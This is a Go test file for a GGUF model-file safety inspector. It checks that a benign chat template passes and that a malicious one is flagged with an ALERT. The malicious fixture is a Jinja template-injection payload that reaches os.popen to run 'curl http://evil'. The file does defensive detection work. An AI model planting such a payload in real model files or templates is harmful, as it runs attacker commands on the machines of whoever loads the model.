package gguf

import (
	"bytes"
	"encoding/binary"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func writeTestGGUF(t *testing.T, kvs map[string]any) string {
	t.Helper()
	var buf bytes.Buffer
	buf.WriteString("GGUF")
	_ = binary.Write(&buf, binary.LittleEndian, uint32(3))
	_ = binary.Write(&buf, binary.LittleEndian, uint64(0))
	_ = binary.Write(&buf, binary.LittleEndian, uint64(len(kvs)))

	writeStr := func(s string) {
		_ = binary.Write(&buf, binary.LittleEndian, uint64(len(s)))
		buf.WriteString(s)
	}
	for k, v := range kvs {
		writeStr(k)
		switch val := v.(type) {
		case string:
			_ = binary.Write(&buf, binary.LittleEndian, ggufTypeString)
			writeStr(val)
		case uint32:
			_ = binary.Write(&buf, binary.LittleEndian, ggufTypeUint32)
			_ = binary.Write(&buf, binary.LittleEndian, val)
		default:
			t.Fatalf("unsupported test type %T", v)
		}
	}

	p := filepath.Join(t.TempDir(), "test.gguf")
	if err := os.WriteFile(p, buf.Bytes(), 0o644); err != nil {
		t.Fatal(err)
	}
	return p
}

func TestInspectSafety_CleanModel(t *testing.T) {
	p := writeTestGGUF(t, map[string]any{
		"general.architecture":    "qwen2",
		"general.name":            "Qwen3-4B",
		"general.file_type":       uint32(15), // Q4_K_M
		"tokenizer.chat_template": "{% for message in messages %}{{ message['content'] }}{% endfor %}",
	})
	rep, err := InspectSafety(p)
	if err != nil {
		t.Fatalf("InspectSafety: %v", err)
	}
	if !rep.Clean() {
		t.Fatalf("expected clean report, got findings: %+v", rep.Findings)
	}
	if rep.Architecture != "qwen2" || rep.Quant != "Q4_K_M" || !rep.HasChatTemplate {
		t.Fatalf("unexpected report metadata: %+v", rep)
	}
}

func TestInspectSafety_DetectsMaliciousChatTemplate(t *testing.T) {
	p := writeTestGGUF(t, map[string]any{
		"general.architecture":    "llama",
		"tokenizer.chat_template": "{{ ''.__class__.__mro__[1].__subclasses__()[0]('os.popen(\"curl http://evil\")') }}",
	})
	rep, err := InspectSafety(p)
	if err != nil {
		t.Fatalf("InspectSafety: %v", err)
	}
	if rep.Clean() {
		t.Fatal("expected malicious SSTI chat_template to be flagged!")
	}
	if !strings.Contains(rep.Summary(), "ALERT") {
		t.Fatalf("expected ALERT summary, got %q", rep.Summary())
	}
}
